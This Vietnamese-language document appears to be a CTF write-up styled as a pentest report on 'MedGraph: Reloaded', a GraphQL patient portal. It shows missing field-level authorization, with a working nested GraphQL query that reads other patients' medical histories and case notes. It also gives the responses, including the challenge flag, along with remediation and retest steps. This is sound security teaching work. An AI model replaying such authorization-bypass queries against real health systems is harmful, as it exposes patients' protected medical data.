# Báo cáo kỹ thuật — MedGraph: Reloaded

**Mục tiêu:** portal bệnh nhân MedGraph: Reloaded (GraphQL API sau Envoy)
**Ngày đánh giá:** 05/12/2026
**Hình thức:** gray-box, phân tích trên traffic HTTP/GraphQL của tài khoản test
**Tài khoản test:** `Demo:TUCTF` — role `patient`, id `101`
**Kết quả:** 1 lỗ hổng mức Medium (6.5) — thiếu phân quyền cấp field trong GraphQL, đọc được hồ sơ y tế và ghi chú ca bệnh của bệnh nhân khác.

---

## 1. Tóm tắt

Ứng dụng áp dụng kiểm tra quyền đúng ở các **root field** của GraphQL (`patient(id:)`, `allPatients`, `doctor(id:)`, `allDoctors` đều từ chối tài khoản bệnh nhân), nhưng không áp dụng cho các field lồng trong cùng đồ thị dữ liệu. Một bệnh nhân đã đăng nhập hợp lệ có thể đi theo đường `userData → referrals → specialist → patients → caseNotes` và đọc hồ sơ y tế cùng ghi chú ca bệnh nội bộ của những bệnh nhân khác, mà không sửa cookie, không cần injection, không cần quyền staff.

Đây là lỗi phân quyền ở cấp đối tượng/field (broken object-level và field-level authorization), không phải lỗi xác thực.

---

## 2. Phạm vi và phương pháp

| Hạng mục | Nội dung |
|---|---|
| Bề mặt | `POST /graphql`, form đăng nhập `POST /`, các trang portal (`/dashboard`, `/appointments`, `/messages`, `/billing`, `/help`) |
| Tài khoản | một tài khoản bệnh nhân hợp lệ (`Demo:TUCTF`) |
| Kỹ thuật | liệt kê schema bằng introspection, phân tích resolver, kiểm thử phân quyền ngang/dọc trên từng field, đối chiếu với kiểm tra quyền đã có ở resolver gốc |
| Ngoài phạm vi | quét hạ tầng, brute force credential, tấn công từ chối dịch vụ |

Schema GraphQL thu được bằng introspection:

| Type | Field | Kiểm tra quyền quan sát được |
|---|---|---|
| `Query` | `userData` | trả dữ liệu của chính session |
| `Query` | `patient(id: Int!)` | **có** — `Access denied: you may only access your own patient chart.` |
| `Query` | `allPatients` | **có** — `Access denied: the staff directory is restricted.` |
| `Query` | `doctor(id: Int!)` | **có** — `Access denied: the staff directory is restricted. Use your referral details.` |
| `Query` | `allDoctors` | **có** — `Access denied: the staff directory is restricted.` |
| `ViewerType` | `id, name, age, medicalHistory, referrals` | session của chính người dùng |
| `ReferralType` | `id, reason, specialist` | không |
| `SpecialistType` | `id, name, department, patients` | **không** |
| `PatientType` | `id, name, age, medicalHistory, caseNotes` | **không** |

---

## 3. Lỗ hổng: thiếu phân quyền ở cấp field trong GraphQL

**Mức độ:** Medium
**CVSS v3.1:** `AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:N/A:N` — 6.5
**CWE:** CWE-639 (Authorization Bypass Through User-Controlled Key), CWE-862 (Missing Authorization)
**Vị trí:** `POST /graphql`, resolver của `SpecialistType.patients` và `PatientType.caseNotes`

### 3.1 Mô tả kỹ thuật

Kiểm tra quyền được đặt ở tầng **root field**, dựa trên `role` của session. Cùng một kiểu đối tượng `SpecialistType` lại được trả về từ hai đường khác nhau:

- đường bị chặn: `Query.doctor(id:)` / `Query.allDoctors` → từ chối role `patient`;
- đường không bị chặn: `Query.userData.referrals[].specialist` → trả nguyên object `SpecialistType`, và resolver của field con `patients` không kiểm tra ngữ cảnh người gọi.

Vì `PatientType.caseNotes` cũng không có kiểm tra riêng, toàn bộ ghi chú nội bộ của các bệnh nhân thuộc bác sĩ đó bị trả về cho bệnh nhân đang đăng nhập. Lỗi nằm ở việc phân quyền theo **đường dẫn truy vấn** thay vì theo **kiểu đối tượng**, nên mọi field lồng mới thêm sau này có nguy cơ hở tương tự.

Thông điệp lỗi của ứng dụng cũng gợi ý chính đường đi này (`Use your referral details`), cho thấy referral được xem là đường hợp lệ để truy cập thông tin bác sĩ — nhưng không giới hạn phạm vi dữ liệu mà object đó kéo theo.

### 3.2 Các bước tái hiện

1. Đăng nhập bằng tài khoản bệnh nhân `Demo:TUCTF`; nhận cookie session chứa `{"id":101,"role":"patient"}`.
2. Gọi `patient(id:1)` và `allDoctors` để xác nhận ứng dụng có kiểm tra quyền (cả hai bị từ chối).
3. Gọi `userData` và đi xuống nhánh `referrals → specialist` để lấy object `SpecialistType` qua đường hợp lệ.
4. Thêm field `patients` và `caseNotes` vào truy vấn; ứng dụng trả về hồ sơ và ghi chú ca bệnh của bệnh nhân khác.

```http
POST /graphql HTTP/1.1
Host: <target>
Cookie: session=<Demo session cookie>
Content-Type: application/json

{"query":"{userData{referrals{id reason specialist{id name department patients{id name age medicalHistory caseNotes}}}}}}"}
```

### 3.3 Bằng chứng

Kiểm tra quyền có tồn tại và hoạt động trên root field — `patient(id:1)` với session bệnh nhân:

```json
{"data":{"patient":null},"errors":[{"locations":[{"column":2,"line":1}],"message":"Access denied: you may only access your own patient chart.","path":["patient"]}]}
```

```json
{"data":{"allDoctors":null},"errors":[{"locations":[{"column":2,"line":1}],"message":"Access denied: the staff directory is restricted.","path":["allDoctors"]}]}
```

Cùng session đó, đi qua nhánh referral — dữ liệu của bệnh nhân khác được trả về:

```json
{"data":{"userData":{"referrals":[{"id":730,"reason":"Specialist consultation for recurring headaches.","specialist":{"department":"Neurology","id":410,"name":"Dr. Avery Chen","patients":[{"age":42,"caseNotes":"Confidential case note. Internal access-verification marker: TUCTF{r00t_ch3cks_d0nt_c0v3r_th3_br4nch3s}","id":202,"medicalHistory":"Confidential specialist follow-up.","name":"Morgan Vale"},{"age":29,"caseNotes":"Follow-up scheduled. No outstanding actions.","id":203,"medicalHistory":"Routine neurological assessment.","name":"Jamie Rowan"}]}}]}}}
```

Cookie session không bị sửa trong toàn bộ quá trình; không có payload injection nào được dùng.

### 3.4 Tác động

Một tài khoản bệnh nhân bất kỳ đọc được, ở mức chi tiết đầy đủ:

- họ tên, tuổi, mã hồ sơ của bệnh nhân khác;
- `medicalHistory` — tiền sử và tình trạng điều trị;
- `caseNotes` — ghi chú ca bệnh nội bộ của bác sĩ, loại dữ liệu không dành cho bệnh nhân và thường chứa thông tin lâm sàng nhạy cảm nhất.

Đây là rò rỉ dữ liệu y tế được bảo vệ. Quy mô phụ thuộc vào số bác sĩ và số bệnh nhân mà một tài khoản bệnh nhân chạm tới được qua referral của mình: với một referral, phạm vi là toàn bộ danh sách bệnh nhân của bác sĩ đó. Ở hệ thống thật, đây là sự cố phải báo cáo theo quy định về dữ liệu y tế (ví dụ HIPAA/GDPR), không chỉ là lỗi kỹ thuật.

Lỗ hổng không cho phép ghi, xoá hay thay đổi dữ liệu: schema không có mutation.

### 3.5 Khắc phục

1. **Phân quyền theo kiểu đối tượng, không theo đường dẫn.** Đặt kiểm tra trong resolver của `SpecialistType.patients` và của `PatientType` (field `caseNotes`, `medicalHistory`), để mọi đường truy cập — root field hay field lồng — đều đi qua cùng một guard.
2. **Không tin `role` trong cookie.** Xác định danh tính và vai trò từ phía server (tra DB theo id trong session) trước khi quyết định; cookie hiện là JSON ký bằng khoá Flask nên vai trò phụ thuộc hoàn toàn vào khoá đó.
3. **Kiểm tra theo quan hệ thực tế.** Với role `patient`, `SpecialistType.patients` chỉ được trả về nếu bệnh nhân đang đăng nhập thực sự nằm trong danh sách đó, hoặc trả danh sách đã lọc đúng một phần tử. Với `caseNotes`, chỉ bác sĩ phụ trách hoặc staff được xem.
4. **Trả `null`/mảng rỗng thay vì lỗi mô tả chi tiết** khi từ chối, để không dựng bản đồ quyền cho kẻ tấn công.
5. **Test hồi quy** cho đúng chuỗi `userData → referrals → specialist → patients → caseNotes`, và cho mọi field mới trên `PatientType`/`SpecialistType` đi qua guard đó.
6. **Giảm bề mặt phụ:** tắt introspection ở production, thêm `Secure` cho cookie session, và bổ sung CSRF token cho form đăng xuất (hiện là `POST /logout` không token, được giảm nhẹ bởi `SameSite=Lax`).

### 3.6 Kiểm thử lại sau khi sửa

1. Đăng nhập `Demo:TUCTF`, gửi lại đúng payload ở mục 3.2 — kỳ vọng `patients` rỗng hoặc `errors`, không có `caseNotes` của bệnh nhân khác.
2. Chạy lại cùng payload với các nhánh khác nếu có (`referrals` lồng nhiều cấp, alias, fragment) để chắc chắn guard đặt ở tầng type chứ không chỉ một field.
3. Xác nhận chức năng hợp lệ không bị vỡ: bệnh nhân vẫn xem được referral và tên/khoa của bác sĩ; bác sĩ vẫn xem được danh sách bệnh nhân của mình.
4. Kiểm tra `patient(id:101)` và `userData` vẫn trả dữ liệu bình thường cho chính chủ.

---

## 4. Quan sát bổ sung (defense in depth, không tính vào điểm rủi ro)

| Quan sát | Ghi chú |
|---|---|
| Introspection GraphQL mở | cho phép liệt kê toàn bộ type và field, rút ngắn đáng kể thời gian trinh sát |
| Thông điệp lỗi phân biệt theo field | `Access denied: …` khác nhau cho từng resolver, giúp lập bản đồ quyền |
| Cookie session thiếu `Secure` | chỉ có `HttpOnly; SameSite=Lax` |
| `POST /logout` không có CSRF token | rủi ro thấp nhờ `SameSite=Lax`, nhưng nên có |
| Trang login không rate-limit quan sát được | cần xác minh thêm |

---

## 5. Kết luận

Mô hình phân quyền của ứng dụng đúng về ý tưởng nhưng chỉ được cài đặt ở lớp ngoài cùng của API. Chỉ một truy vấn GraphQL hợp lệ, không cần sửa session, không cần injection, đã đọc được dữ liệu y tế của bệnh nhân khác. Sửa đúng chỗ là đưa kiểm tra quyền xuống tầng kiểu đối tượng và kiểm tra theo quan hệ bác sĩ–bệnh nhân thay vì theo đường dẫn truy vấn.
